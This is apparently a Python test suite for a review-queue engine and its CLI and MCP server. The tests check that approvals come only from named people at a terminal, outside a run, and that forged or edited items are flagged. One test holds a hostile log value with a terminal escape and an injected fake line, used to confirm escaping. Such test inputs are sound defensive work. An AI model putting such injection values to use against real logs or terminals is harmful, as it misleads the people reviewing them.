            with self.subTest(step=step):
                items, [unreadable] = self.engine.readable_items(None)
                self.assertEqual(items, [])
                self.assertIn("a later approval that can't be read", unreadable["problem"])
                with self.assertRaisesRegex(engine.EngineError, "a later approval that can't be read"):
                    self.engine.item(asked)
                self.assertEqual(json.loads(self.engine.item_path(asked).read_text())["status"], "open")
        record.write_text(good)
        self.assertEqual(self.engine.item(asked)["answer"]["by"], "usr_denies")

    def test_a_record_with_a_damaged_history_can_still_be_answered(self):
        for old in (True, False):  # True: from before the run kept what is unanswered
            for history in (None, 5, "x", [None], [{"approval": "x"}], [{"approval": {"id": [1]}}],
                            [{"approval": {"id": 1}}, {"approval": {"id": "sha256:1"}}], [{"earlierApprovals": 5}]):
                with self.subTest(old=old, history=history):
                    run = self.asks_to_send()
                    record = self.engine.record_path(run["runId"])
                    kept = json.loads(record.read_text())
                    kept["steps"]["read"]["history"] = kept["steps"].setdefault("send", {})["history"] = history
                    if old:
                        del kept["unanswered"]
                    record.write_text(json.dumps(kept))
                    asked = run["pending"]["id"]
                    self.assertEqual(self.engine.item(asked)["status"], "open")
                    with mock.patch.object(self.engine, "close_for_run"):  # its file isn't updated
                        run = self.engine.approve(run["runId"], by="usr_1")
                    self.assertEqual(run["steps"]["send"]["status"], "completed")
                    self.assertEqual(self.engine.item(asked)["answer"]["by"], "usr_1")
        item = {"id": "sha256:" + "1" * 64, "source": {"step": "send"}}
        first, last = ({"id": item["id"], "by": by} for by in ("usr_1", "usr_2"))
        for step in ({"history": [{"approval": first}, {"approval": last}]}, {"earlierApprovals": [first, last]},
                     {"approval": last, "earlierApprovals": [first]},
                     {"earlierApprovals": [last], "history": [{"approval": first}]}):
            self.assertEqual(self.engine.given({"unanswered": [], "steps": {"send": step}}, item)["by"], "usr_2")
        for step in ({"approval": "x"}, "x", None):  # with no earlier one to take for it
            self.assertIsNone(self.engine.given({"unanswered": [], "steps": {"send": step}}, item))
            self.assertEqual(self.engine.unanswered({"steps": {"send": step}}), [])

    def test_resume_logs_an_item_nested_too_deep_to_put_back(self):
        run = self.asks_to_send()
        lines, self.engine.log = [], lambda text: lines.append(text)
        self.engine.item_path(run["pending"]["id"]).unlink()
        with mock.patch.object(self.engine, "write", side_effect=RecursionError("too deep")):
            self.assertEqual(self.engine.resume(run["runId"])["status"], "input_required")
        self.assertIn("couldn't be put back in the queue (RecursionError", "".join(lines))

    def test_a_cancel_reaches_the_delegates(self):
        run = self.engine.open("loop", passport="barry")
        child = self.engine.delegate(run, "map", "explore", ["Find it."])
        self.assertIsNone(self.engine.escalate(run, "q", "Go ahead?"))
        path, _, bad = next(self.broken(self.engine.load(run["runId"])))
        path.write_text(bad)
        self.engine.cancel(run["runId"])
        self.assertEqual(self.engine.load(run["runId"])["status"], "cancelled")
        self.assertEqual(self.engine.stop_request(child["runId"])["root"], run["runId"])


class Escalations(Base):
    def test_an_escalation_waits_for_an_answer_its_loop_reads_once(self):
        e = self.engine
        run = e.open("loop")
        self.assertIsNone(e.escalate(run, "which-repo", "Which repo should I release?"))
        self.assertEqual(run["status"], "input_required")
        self.assertIsNone(e.escalate(run, "which-repo", "Which repo should I release?"))  # still waiting
        [item] = e.items()
        self.assertEqual((item["kind"], item["present"]["question"]), ("escalation", "Which repo should I release?"))
        with self.assertRaisesRegex(engine.EngineError, "answered with text"):
            e.answer_item(item["id"], "approved")
        e.answer_item(item["id"], "answered", text="ai-hive")
        run = e.load(run["runId"])
        self.assertEqual(run["status"], "working")
        self.assertEqual(e.escalate(run, "which-repo", "Which repo should I release?"), "ai-hive")
        self.assertEqual(audit_kinds(self.audit)[-2:], ["escalation.raised", "escalation.answered"])
        self.assertNotIn("ai-hive", self.audit.read_text())  # the answer's text stays in the run

    def test_an_escalation_expires_too(self):
        run = self.engine.open("loop")
        self.engine.escalate(run, "q", "Go ahead?")
        self.later = timedelta(days=8)
        self.assertEqual(self.engine.items(None)[0]["status"], "expired")
        self.assertEqual(self.engine.load(run["runId"])["status"], "failed")


class Drift(Base):
    AGENT = {"passport": "patricia", "version": 3, "sha256": "a" * 64}

    def test_drift_never_expires_and_is_answered_without_a_run(self):
        item = self.engine.drift(self.AGENT, "eval_2026-10-26", {"baseline": 12, "runs": [9, 10]})
        self.assertIsNone(item["expiresAt"])
        self.later = timedelta(days=365)
        self.assertEqual([i["id"] for i in self.engine.items()], [item["id"]])
        with self.assertRaisesRegex(engine.EngineError, "deny needs a reason"):
            self.engine.answer_item(item["id"], "denied")
        answered = self.engine.answer_item(item["id"], "denied", reason="hold until the model is fixed")
        self.assertEqual(answered["status"], "answered")
        entry = last_entry(self.audit, "drift.answered")
        self.assertEqual((entry["agent"], entry["decision"], entry["via"]), (self.AGENT, "denied", "cli"))
        with self.assertRaisesRegex(engine.EngineError, "only an open item"):
            self.engine.answer_item(item["id"], "approved")

    def test_an_item_takes_answers_only_from_the_approvers_it_presents(self):
        def ask(approval):
            return self.engine.drift(self.AGENT, "eval_2026-10-26", {"approval": approval})["id"]
        named = {"approvers": ["usr_a", "usr_b"], "identity": "recorded"}
        item = ask(named)
        for via in ("cli", "mcp"):
            with self.assertRaisesRegex(engine.EngineError, "usr_c isn't one of those who may answer"):
                self.engine.answer_item(item, "approved", by="usr_c", via=via)
            entry = last_entry(self.audit, "answer.refused")
            self.assertEqual((entry["item"], entry["by"], entry["via"], entry["why"]), (item, "usr_c", via, "not-named"))
        with self.assertRaisesRegex(engine.EngineError, "deny needs a reason"):
            self.engine.answer_item(item, "denied", by="usr_c")
        self.assertEqual(self.engine.answer_item(item, "approved", by="usr_b")["answer"]["by"], "usr_b")
        with self.assertRaisesRegex(engine.EngineError, "needs proof"):
            self.engine.answer_item(ask(dict(named, identity="verified")), "approved", by="usr_a")
        for odd in (None, [], "usr_a", {}, {"approvers": "usr_a", "identity": "recorded"}, {"approvers": ["usr_a"]}):
            with self.subTest(odd=odd), self.assertRaisesRegex(engine.EngineError, "refused: "):
                self.engine.answer_item(ask(odd), "approved", by="usr_a")

    def test_a_package_has_no_approvers_to_check_yet(self):
        item = self.engine.package_request({"name": "web-discovery", "version": "1.0.0"}, "sha256:" + "c" * 64, "Use", "shared",
                                           "the web team", {"approval": {"approvers": ["usr_a"], "identity": "recorded"}})
        self.assertEqual(self.engine.answer_item(item["id"], "approved", by="usr_b")["answer"]["by"], "usr_b")

    def test_a_flag_is_a_drift_item_with_its_finding_audited_as_a_flag(self):
        item = self.engine.drift(self.AGENT, "eval_2026-10-26", {"runs": [12]}, finding="cost")
        self.assertEqual((item["kind"], item["source"]["finding"]), ("drift", "cost"))
        flagged = last_entry(self.audit, "eval.flagged")
        self.assertEqual((flagged["item"], flagged["result"], flagged["finding"]), (item["id"], "eval_2026-10-26", "cost"))
        with self.assertRaisesRegex(engine.EngineError, "a trust evaluation finds one of"):
            self.engine.drift(self.AGENT, "eval_2026-10-26", {}, finding="slow")


class SameSecond(Base):
    """The same request made twice in one second keeps both items: an item's ID is the digest
    of its kind, source, presentation and creation time, which is to the second, so the
    second request takes the next second no item holds rather than overwrite the first."""
    AT = datetime(2026, 12, 9, 15, 30, 0, 250000, tzinfo=timezone.utc)
    REQUESTS = {
        "package": lambda e: e.package_request({"name": "web-discovery", "version": "1.0.0"}, "sha256:" + "c" * 64,
                                               "Discover the outcome", "shared", "the web team",
                                               {"owner": "usr_owner"}),
        "team": lambda e: e.team_request({"team": "triage", "version": 1}, "sha256:" + "d" * 64, "Triage bugs",
                                         "acme", {"owner": "usr_owner"}),
        "quality": lambda e: e.quality_request({"quality": "answers", "version": 1}, "sha256:" + "e" * 64,
                                               "Answer support mail", {"owner": "usr_owner"}),
        "drift": lambda e: e.drift(Drift.AGENT, "eval_2026-12-09", {"baseline": 12, "runs": [9]}),
    }

    def test_an_answered_item_survives_the_same_request_in_the_same_second(self):
        for kind, request in self.REQUESTS.items():
            with self.subTest(kind):
                e = engine.Engine(self.tmp / kind / "runs", log=lambda *a: None, actor="usr_7f3a",
                                  clock=lambda: self.AT)
                first = request(e)
                e.answer_item(first["id"], "approved")
                second, third = request(e), request(e)
                self.assertEqual(3, len({first["id"], second["id"], third["id"]}))
                self.assertEqual(["2026-12-09T15:30:00Z", "2026-12-09T15:30:01Z", "2026-12-09T15:30:02Z"],
                                 [i["createdAt"] for i in (first, second, third)])
                kept = {i["id"]: i for i in e.items(status=None)}
                self.assertEqual(("answered", "approved"), (kept[first["id"]]["status"],
                                                            kept[first["id"]]["answer"]["decision"]))
                self.assertEqual(["open", "open"], [kept[i["id"]]["status"] for i in (second, third)])
                for item in kept.values():  # each still gives its own ID
                    self.assertEqual(item["id"], engine.check_audit.digest(
                        {k: item[k] for k in ("kind", "source", "present", "createdAt")}))
                named = [json.loads(line).get("item") for line in (self.tmp / kind / "audit.jsonl").read_text()
                         .splitlines() if not json.loads(line)["kind"].endswith(".answered")]
                self.assertEqual([first["id"], second["id"], third["id"]], named)

    def test_a_lock_that_cant_be_taken_is_refused_with_its_path(self):
        e = engine.Engine(self.tmp / "runs", log=lambda *a: None, actor="usr_7f3a", clock=lambda: self.AT)
        with mock.patch.object(engine.check_audit, "locked", side_effect=OSError(13, "Permission denied")):
            with self.assertRaisesRegex(engine.EngineError, r"queue lock .*\.lock: .*Permission denied"):
                self.REQUESTS["team"](e)
        self.assertEqual([], e.items(status=None))
        self.assertFalse((self.tmp / "audit.jsonl").exists())

    def test_a_request_a_second_later_keeps_its_own_time(self):
        clock = [self.AT]
        e = engine.Engine(self.tmp / "runs", log=lambda *a: None, actor="usr_7f3a", clock=lambda: clock[0])
        first = self.REQUESTS["team"](e)
        clock[0] += timedelta(seconds=1)
        second = self.REQUESTS["team"](e)
        self.assertEqual(["2026-12-09T15:30:00Z", "2026-12-09T15:30:01Z"], [first["createdAt"], second["createdAt"]])
        self.assertEqual(2, len(e.items()))


class Listing(Base):
    """review_queue.py list marks a package request whose configuration is revoked, so the
    person who answers from the list sees what show would tell them (#517)."""
    PACKAGE = {"name": "web-discovery", "version": "1.0.0"}

    def request(self, present):
        return self.engine.package_request(self.PACKAGE, "sha256:" + "c" * 64, "Discover the outcome", "shared",
                                           "the web team", present)

    def test_a_revoked_package_request_is_marked_and_an_ordinary_one_is_not(self):
        revoked = self.request({"owner": "usr_owner", "revoked": {
            "at": "2026-12-13T10:00:00Z", "by": "usr_owner", "reason": "leaks the token",
            "note": "a revoked configuration can't be approved again"}})
        ordinary = self.request({"owner": "usr_owner"})
        marker = ", revoked: can't be released"
        self.assertTrue(review_queue.summary(revoked).endswith(
            "package     open      package web-discovery 1.0.0 for 'Discover the outcome', shared the web team"
            + marker))
        self.assertTrue(review_queue.summary(ordinary).endswith(
            "package     open      package web-discovery 1.0.0 for 'Discover the outcome', shared the web team"))
        drift = self.engine.drift(Drift.AGENT, "eval_2026-12-13", {"baseline": 12, "runs": [9]})
        drift["present"]["revoked"] = {"at": "2026-12-13T10:00:00Z"}  # only a package item carries the marker
        self.assertNotIn(marker, review_queue.summary(drift))


class Malformed(Base):
    """One malformed item, a queue file whose present is missing or null, can't stop list from
    showing the rest; and no request puts one in the queue (#543)."""

    def test_list_marks_an_item_without_a_presentation_and_prints_every_other_item(self):
        run = self.paused([BLAST])
        approval = run["pending"]["id"]
        team = self.engine.team_request({"team": "triage", "version": 1}, "sha256:" + "d" * 64, "Triage bugs",
                                        "acme", {"owner": "usr_owner"})
        package = self.engine.package_request({"name": "web-discovery", "version": "1.0.0"}, "sha256:" + "c" * 64,
                                              "Discover the outcome", "shared", "the web team", {"owner": "usr_owner"})
        well_formed = {i["id"]: review_queue.summary(i) for i in self.engine.items()}
        for broken, how in ((package, None), (team, "missing")):
            path = self.engine.item_path(broken["id"])
            item = json.loads(path.read_text())
            if how == "missing":
                del item["present"]
            else:
                item["present"] = how
            path.write_text(json.dumps(item))
        escalation = dict(package, kind="escalation", source={"runId": "run_x"}, present=None)
        self.assertIn("asks: (no question recorded), malformed", review_queue.summary(escalation))
        out = io.StringIO()
        with contextlib.redirect_stdout(out):
            self.assertEqual(0, review_queue.cmd_list(argparse.Namespace(all=False), self.engine))
        lines = out.getvalue().splitlines()
        self.assertEqual(3, len(lines))
        note = ", malformed: it presents nothing to judge; see show"
        for item_id, line in well_formed.items():
            if item_id == approval:
                self.assertIn(line, lines)  # a well-formed item's line is unchanged
            else:
                self.assertIn(line + note, lines)

    def test_a_request_must_present_an_object(self):
        for present in (None, "owner usr_owner", ["usr_owner"]):
            with self.subTest(present=present), self.assertRaisesRegex(engine.EngineError, "as an object"):
                self.engine.package_request({"name": "web-discovery", "version": "1.0.0"}, "sha256:" + "c" * 64,
                                            "Discover the outcome", "shared", "the web team", present)
        self.assertEqual([], self.engine.items())


class Refusals(Base):
    def test_a_step_runs_marked_as_inside_its_run(self):
        seen = []

        def agent(inp, key, cap):
            try:
                engine.answering_here("mcp")
            except engine.EngineError as err:
                seen.append(str(err))
            return inp, {"usd": 0, "tokens": 0}
        e = engine.Engine(self.tmp / "runs", workers={"agent": agent}, log=lambda *a: None)
        run = e.open("loop")
        e.append(run, {"id": "s", "worker": "agent", "input": {}})
        e.execute(run)
        self.assertEqual(len(seen), 1)
        self.assertIn("from inside run", seen[0])
        self.assertNotIn(engine.RUN_ENV, os.environ)

    def test_the_engine_refuses_an_answer_from_inside_a_run_whatever_calls_it(self):
        run = self.paused([BLAST])
        item = self.engine.drift(Drift.AGENT, "eval_1", {})
        os.environ[engine.RUN_ENV] = "run_x"
        try:
            for answer in (lambda: self.engine.approve(run["runId"]),
                           lambda: self.engine.answer_item(item["id"], "approved")):
                with self.assertRaisesRegex(engine.EngineError, "from inside run run_x"):
                    answer()
        finally:
            del os.environ[engine.RUN_ENV]
        self.assertEqual(self.engine.load(run["runId"])["status"], "input_required")
        self.assertEqual(len(self.engine.items()), 2)

    def cli(self, *args, terminal, env_extra=None):
        env = dict(os.environ, WORKFLOWS_HIVE_ACTOR="usr_7f3a", **(env_extra or {}))
        argv = [sys.executable, "-B", str(SCRIPTS / "review_queue.py"), "--state-dir", str(self.tmp / "runs"), *args]
        if terminal:
            return at_terminal(*argv, env=env)
        p = subprocess.run(argv, capture_output=True, text=True, stdin=subprocess.DEVNULL, env=env)
        return p.returncode, p.stdout + p.stderr

    @unittest.skipUnless(os.name == "posix", "needs a pseudo-terminal")
    def test_the_command_answers_only_at_a_terminal_and_outside_a_run(self):
        run = self.paused([BLAST])
        pid = run["pending"]["id"]
        code, out = self.cli("approve", pid, terminal=False)
        self.assertEqual(code, 1)
        self.assertIn("without an interactive terminal", out)
        code, out = self.cli("approve", pid, terminal=True, env_extra={engine.RUN_ENV: "run_x"})
        self.assertEqual(code, 1)
        self.assertIn("from inside run run_x", out)
        code, out = self.cli("approve", "0123456789abcdef", terminal=True)
        self.assertEqual(code, 1)
        self.assertIn("no item 0123456789abcdef", out)
        self.assertEqual(self.engine.load(run["runId"])["status"], "input_required")
        code, out = self.cli("approve", pid[7:19], terminal=True)
        self.assertEqual(code, 0, out)
        approval = self.engine.load(run["runId"])["steps"]["send"]["approval"]
        self.assertEqual((approval["decision"], approval["via"]), ("approved", "cli"))
        code, out = self.cli("list", "--all", terminal=False)
        self.assertIn(f"{pid[7:19]}  approval    answered", out)

    @unittest.skipUnless(os.name == "posix", "needs a pseudo-terminal")
    def test_the_command_denies_with_direction(self):
        run = self.paused([BLAST])
        code, out = self.cli("deny", run["pending"]["id"], "--reason", "wrong group", "--direction",
                             Steering.DIRECTION, terminal=True)
        self.assertEqual(code, 0, out)
        run = self.engine.load(run["runId"])
        self.assertEqual((run["status"], run["steps"]["send"]["approval"]["direction"]),
                         ("working", Steering.DIRECTION))


class Mcp(Base):
    def start(self, elicitation=True, version="2025-06-18"):
        env = dict(os.environ, WORKFLOWS_HIVE_ACTOR="usr_7f3a")
        env.pop(engine.RUN_ENV, None)
        self.p = subprocess.Popen([sys.executable, "-B", str(SCRIPTS / "queue_mcp.py"), "--state-dir",
                                   str(self.tmp / "runs")], stdin=subprocess.PIPE, stdout=subprocess.PIPE,
                                  stderr=subprocess.DEVNULL, text=True, env=env)
        self.addCleanup(self.p.wait)
        self.addCleanup(self.p.stdin.close)
        self.n = 0
        caps = {"elicitation": {}} if elicitation else {}
        result = self.request("initialize", {"protocolVersion": version, "capabilities": caps,
                                             "clientInfo": {"name": "test", "version": "0"}})
        self.send({"jsonrpc": "2.0", "method": "notifications/initialized"})
        return result

    def send(self, message):
        self.p.stdin.write(json.dumps(message) + "\n")
        self.p.stdin.flush()

    def read(self):
        return json.loads(self.p.stdout.readline())

    def request(self, method, params=None, reply=None):
        """Send a request; answer an elicitation with reply when one comes first."""
        self.n += 1
        self.send({"jsonrpc": "2.0", "id": self.n, "method": method, "params": params or {}})
        while True:
            message = self.read()
            if message.get("method") == "elicitation/create":
                self.elicited = message["params"]
                self.send({"jsonrpc": "2.0", "id": message["id"], "result": reply})
                continue
            self.assertEqual(message["id"], self.n)
            return message.get("result", message.get("error"))

    def tools(self):
        return [t["name"] for t in self.request("tools/list")["tools"]]

    def call(self, name, reply=None, **args):
        result = self.request("tools/call", {"name": name, "arguments": args}, reply)
        return result["content"][0]["text"], result.get("isError", False)

    def test_reads_list_show_and_resources(self):
        run = self.paused([BLAST])
        self.start()
        self.assertIn(run["pending"]["id"], self.call("list_items")[0])
        self.assertIn("Game moved to 7pm.", self.call("show_item", id=run["pending"]["id"])[0])
        [resource] = self.request("resources/list")["resources"]
        contents = self.request("resources/read", {"uri": resource["uri"]})["contents"][0]
        self.assertEqual(json.loads(contents["text"])["id"], run["pending"]["id"])

    def test_an_edited_item_is_marked_and_the_person_is_told(self):
        drift = self.engine.drift({"passport": "barry", "version": 8, "sha256": "e" * 64}, "r", {"summary": "fell"})
        path = self.engine.item_path(drift["id"])
        self.start()
        note = "its contents no longer give its ID"
        for edited in (False, True):
            if edited:
                path.write_text(json.dumps(dict(drift, present={"summary": "fine"})))
            for call in (("list_items", {}), ("show_item", {"id": drift["id"]})):
                result = self.request("tools/call", {"name": call[0], "arguments": call[1]})
                self.assertEqual(note in json.dumps(result), edited)

    def test_nobody_is_asked_about_an_edited_item_of_any_kind(self):
        """Put back before the reply, it would be answered on what the person didn't read."""
        agent, config = {"passport": "barry", "version": 8, "sha256": "e" * 64}, "sha256:" + "d" * 64
        self.start()
        for item in (self.engine.drift(agent, "r", {"summary": "fell"}),
                     self.engine.team_request({"team": "t", "version": 1}, config, "u", "acme", {"summary": "fell"}),
                     self.engine.quality_request({"quality": "q", "version": 1}, config, "u", {"summary": "fell"}),
                     self.engine.package_request({"name": "p", "version": "1.0.0"}, config, "u", "shared", "all", {"summary": "fell"})):
            path = self.engine.item_path(item["id"])
            path.write_text(json.dumps(dict(item, present={"summary": "fine"})))
            self.elicited = None
            with self.subTest(kind=item["kind"]):
                text, error = self.call("answer_item", id=item["id"], reply={
                    "action": "accept", "content": {"decision": "approve"}})
                self.assertTrue(error)
                self.assertIn("can't be answered: its contents no longer give its ID", text)
                self.assertIsNone(self.elicited)

    def test_a_client_without_elicitation_gets_the_queue_read_only(self):
        run = self.paused([BLAST])
        self.start(elicitation=False)
        self.assertEqual(self.tools(), ["list_items", "show_item"])
        error = self.request("tools/call", {"name": "answer_item", "arguments": {"id": run["pending"]["id"]}})
        self.assertIn("no tool answer_item", error["message"])
        self.assertEqual(self.engine.load(run["runId"])["status"], "input_required")

    def test_the_decision_comes_from_the_person_never_the_arguments(self):
        run = self.paused([BLAST])
        self.assertEqual(self.start(version="2025-11-25")["protocolVersion"], "2025-11-25")
        self.assertIn("answer_item", self.tools())
        self.assertEqual(list(next(t for t in self.request("tools/list")["tools"]
                                   if t["name"] == "answer_item")["inputSchema"]["properties"]), ["id"])
        text, error = self.call("answer_item", reply={"action": "accept", "content": {"decision": "approve"}},
                                id=run["pending"]["id"], decision="deny", reason="the model says no")
        self.assertFalse(error, text)
        self.assertIn("Game moved to 7pm.", self.elicited["message"])
        run = self.engine.load(run["runId"])
        self.assertEqual(run["steps"]["send"]["approval"]["decision"], "approved")
        self.assertEqual(last_entry(self.audit, "approval.answered")["via"], "mcp")

    def test_an_open_runs_approval_also_asks_for_direction(self):
        run = self.paused([BLAST])
        self.start()
        text, error = self.call("answer_item", id=run["pending"]["id"], reply={
            "action": "accept", "content": {"decision": "approve", "direction": Steering.DIRECTION}})
        self.assertFalse(error, text)
        self.assertIn("direction", self.elicited["requestedSchema"]["properties"])
        run = self.engine.load(run["runId"])
        self.assertEqual(run["steps"]["send"]["approval"]["direction"], Steering.DIRECTION)
        ask = self.engine.open("loop")
        self.engine.escalate(ask, "q", "Which group?")
        self.call("answer_item", id=self.engine.items()[0]["id"], reply={"action": "decline"})
        self.assertNotIn("direction", self.elicited["requestedSchema"]["properties"])

    def test_a_malformed_reply_is_a_tool_error_and_the_server_carries_on(self):
        run = self.paused([BLAST])
        ask = self.engine.open("loop")
        self.engine.escalate(ask, "q", "Go ahead?")
        escalation = next(i for i in self.engine.items() if i["kind"] == "escalation")
        self.start()
        for item_id, reply in ((escalation["id"], {"action": "accept", "content": {"answer": 7}}),
                               (run["pending"]["id"], {"action": "accept", "content": {"decision": ["approve"]}}),
                               (run["pending"]["id"], {"action": "accept", "content": "approve"}),
                               (run["pending"]["id"], {"action": "accept",
                                                       "content": {"decision": "deny", "reason": 7}})):
            with self.subTest(reply=reply):
                text, error = self.call("answer_item", reply=reply, id=item_id)
                self.assertTrue(error, text)
        self.n += 1
        self.send({"jsonrpc": "2.0", "id": self.n, "method": "tools/call",
                   "params": {"name": "answer_item", "arguments": {"id": run["pending"]["id"]}}})
        elicit = self.read()
        self.p.stdin.write("[1, 2]\n")  # not a message, while the server waits on the person
        self.send({"jsonrpc": "2.0", "id": elicit["id"], "result": {"action": "decline"}})
        self.assertIn("not answered", self.read()["result"]["content"][0]["text"])
        self.assertEqual(self.request("ping"), {})
        self.assertEqual(len(self.engine.items()), 2)

    def test_a_declined_elicitation_answers_nothing(self):
        run = self.paused([BLAST])
        self.start()
        text, _ = self.call("answer_item", reply={"action": "decline"}, id=run["pending"]["id"])
        self.assertIn("not answered", text)
        self.assertEqual(self.engine.load(run["runId"])["status"], "input_required")
        self.assertEqual(self.engine.items()[0]["status"], "open")


class LiveRevocation(Base):
    """list, show and the MCP server mark an open package request whose configuration the
    audit log records as revoked, read live, so a revocation after the request was queued
    shows too; the queued item isn't rewritten (#542)."""
    PACKAGE = Listing.PACKAGE
    CONFIG = "sha256:" + "c" * 64
    start, send, read, request, call = Mcp.start, Mcp.send, Mcp.read, Mcp.request, Mcp.call

    def ask(self, config, present=None):
        return self.engine.package_request(self.PACKAGE, config, "Discover the outcome", "shared", "the web team",
                                           present or {"owner": "usr_owner"})

    def listed(self, all_=False):
        out = io.StringIO()
        with contextlib.redirect_stdout(out):
            review_queue.cmd_list(argparse.Namespace(all=all_), self.engine)
        return out.getvalue().splitlines()

    def shown(self, item_id):
        out = io.StringIO()
        with contextlib.redirect_stdout(out):
            review_queue.cmd_show(argparse.Namespace(id=item_id), self.engine)
        return out.getvalue()

    def test_a_revocation_after_the_request_is_marked_live(self):
        asked = self.ask(self.CONFIG)
        other = self.ask("sha256:" + "e" * 64)
        before = {i: self.engine.item_path(i).read_bytes() for i in (asked["id"], other["id"])}
        self.assertFalse(any("revoked" in line for line in self.listed()))
        self.assertNotIn("note:", self.shown(asked["id"]))
        self.engine.package_revoke(self.CONFIG, "sha256:" + "f" * 64, by="usr_owner")
        lines = self.listed()
        marker = ", a release of this configuration was revoked: see show"
        self.assertTrue(any(line.startswith(asked["id"][7:19]) and line.endswith(marker)
                            for line in lines), lines)
        self.assertFalse(any(line.startswith(other["id"][7:19]) and "revoked" in line for line in lines), lines)
        shown = self.shown(asked["id"])
        self.assertIn("note: the audit log records that \"usr_owner\" revoked a release of this configuration "
                      "at ", shown)
        self.assertIn("package_approval.py status says whether it holds this one", shown)
        self.assertNotIn("note:", self.shown(other["id"]))
        self.assertEqual(before, {i: self.engine.item_path(i).read_bytes() for i in before})  # nothing rewritten
        self.start()
        text = self.request("tools/call", {"name": "list_items", "arguments": {}})["content"]
        self.assertEqual(2, len(text))
        self.assertIn(f"{asked['id']}: the audit log records that \"usr_owner\" revoked", text[1]["text"])
        self.assertNotIn(other["id"], text[1]["text"])
        shown = self.request("tools/call", {"name": "show_item", "arguments": {"id": asked["id"]}})["content"]
        self.assertIn("revoked a release of this configuration", shown[1]["text"])
        self.call("answer_item", reply={"action": "decline"}, id=asked["id"])
        self.assertIn("\n\nNote: the audit log records that \"usr_owner\" revoked", self.elicited["message"])
        self.assertEqual(before, {i: self.engine.item_path(i).read_bytes() for i in before})

    def test_a_revocation_before_the_request_keeps_its_marker_and_is_shown_live_too(self):
        self.engine.package_revoke(self.CONFIG, "sha256:" + "f" * 64, by="usr_owner")
        asked = self.ask(self.CONFIG, {"owner": "usr_owner", "revoked": {
            "at": "2026-12-13T10:00:00Z", "by": "usr_owner", "reason": "leaks the token",
            "note": "a revoked configuration can't be approved again"}})
        [line] = self.listed()
        self.assertTrue(line.endswith(", revoked: can't be released"), line)  # one marker, not two
        self.assertIn("note: the audit log records that \"usr_owner\" revoked", self.shown(asked["id"]))

    def test_only_an_open_package_request_is_marked(self):
        asked = self.ask(self.CONFIG)
        self.engine.package_revoke(self.CONFIG, "sha256:" + "f" * 64, by="usr_owner")
        self.engine.answer_item(asked["id"], "denied", by="usr_owner", reason="revoked")
        self.assertFalse(any("a release of this configuration was revoked" in line for line in self.listed(all_=True)))
        self.assertNotIn("note:", self.shown(asked["id"]))
        self.assertIsNone(engine.Engine.revocation(dict(asked, kind="team"), self.engine.revocations()))

    def test_the_marker_is_about_the_configuration_not_this_request(self):
        """#558: a revocation is of one use, scope and audience, and the log names only the
        configuration, so another use's request on it isn't called revoked."""
        other_use = self.engine.package_request(self.PACKAGE, self.CONFIG, "Another use", "shared", "another team",
                                                {"owner": "usr_owner"})
        self.engine.package_revoke(self.CONFIG, "sha256:" + "f" * 64, by="usr_owner")
        [line] = self.listed()
        self.assertTrue(line.endswith(", a release of this configuration was revoked: see show"), line)
        self.assertNotIn("revoked: can't be released", line)
        self.assertIn("for one use, scope and audience, which may not be this request's: package_approval.py status "
                      "says whether it holds this one", self.shown(other_use["id"]))

    def test_log_values_in_the_note_are_escaped(self):
        asked = self.ask(self.CONFIG)
        hostile = "\x1b[2Jnobody\nnote: fake line"
        self.engine.package_revoke("sha256:" + "e" * 64, "sha256:" + "f" * 64, by="usr_owner")  # a chain to extend
        last = json.loads(self.engine.audit_path.read_text().splitlines()[-1])
        entry = {"seq": last["seq"] + 1, "at": last["at"], "prev": last["hash"], "kind": "package.revoked",
                 "package": self.CONFIG, "record": "sha256:" + "f" * 64, "by": hostile, "via": "cli"}
        entry["hash"] = engine.check_audit.entry_hash(entry)  # written by hand: the engine refuses such a by
        with self.engine.audit_path.open("a") as log:
            log.write(json.dumps(entry) + "\n")
        self.assertIn(self.CONFIG, self.engine.revocations())
        shown = self.shown(asked["id"])
        self.assertNotIn("\x1b", shown)
        self.assertEqual(1, sum(line.startswith("note:") for line in shown.splitlines()))  # no forged line
        self.assertIn(json.dumps(hostile), shown)

    def test_an_unreadable_log_marks_nothing_and_stops_nothing(self):
        self.ask(self.CONFIG)
        self.engine.package_revoke(self.CONFIG, "sha256:" + "f" * 64, by="usr_owner")
        self.engine.audit_path.write_bytes(b"\xff\xfe not a log")
        self.assertEqual({}, self.engine.revocations())
        self.assertEqual(1, len(self.listed()))


class Unasked(LiveRevocation):
    """An open item that waits on no run and that the audit log has no request for is marked
    wherever a person sees it: anyone who can write the queue folder could have put it there."""
    MARK, NOTE = ", not in the audit log: see show", "the audit log has no request for this item"
    test_a_revocation_after_the_request_is_marked_live = None

    def asked(self):
        """One item of each kind, asked for by the engine."""
        agent, subject = {"passport": "barry", "version": 8, "sha256": "e" * 64}, {"version": 1}
        return [self.engine.drift(agent, "r", {"summary": "fell"}), self.engine.drift(agent, "r", {}, "cost"),
                self.engine.team_request({"team": "t", **subject}, self.CONFIG, "u", "acme", {}),
                self.engine.quality_request({"quality": "q", **subject}, self.CONFIG, "u", {}), self.ask(self.CONFIG)]

    def forged(self, item):
        """item made again, a day later, by something other than the engine: well formed, with a right ID."""
        made = dict(item, createdAt="2030-01-01T00:00:00Z")
        made["id"] = engine.check_audit.digest({k: made[k] for k in ("kind", "source", "present", "createdAt")})
        self.engine.item_path(made["id"]).write_text(json.dumps(made))
        return made

    def test_a_request_nobody_made_is_marked_wherever_it_is_shown(self):
        self.start()
        run = self.paused([BLAST])
        for item in self.asked():
            forged = self.forged(item)
            for i, marked in ((item, False), (forged, True), (run["pending"], False)):
                with self.subTest(kind=item["kind"], forged=marked):
                    [line] = [x for x in self.listed() if x.startswith(i["id"][7:19])]
                    self.assertEqual(line.endswith(self.MARK), marked, line)
                    self.assertEqual(f"warning: {self.NOTE}" in self.shown(i["id"]), marked)
                    listed = self.request("tools/call", {"name": "list_items", "arguments": {}})["content"]
                    self.assertEqual(f"{i['id']}: {self.NOTE}" in listed[-1]["text"], marked)
                    read = self.request("resources/read", {"uri": queue_mcp.URI + i["id"][7:]})["contents"]
                    self.assertEqual(self.NOTE in read[-1]["text"], marked)
                    if i is not run["pending"]:
                        self.call("answer_item", id=i["id"], reply={"action": "decline"})
                        self.assertEqual(f"\n\nNote: {self.NOTE}" in self.elicited["message"], marked)
            self.assertEqual(self.engine.answer_item(forged["id"], "approved")["status"], "answered")  # a warning only
            self.assertNotIn(self.NOTE, self.shown(forged["id"]))

    def test_a_refused_answer_to_it_isnt_a_request_for_it(self):
        team = self.engine.team_request({"team": "t", "version": 1}, self.CONFIG, "u", "acme",
                                        {"approval": {"approvers": ["usr_owner"], "identity": "recorded"}})
        forged = self.forged(team)
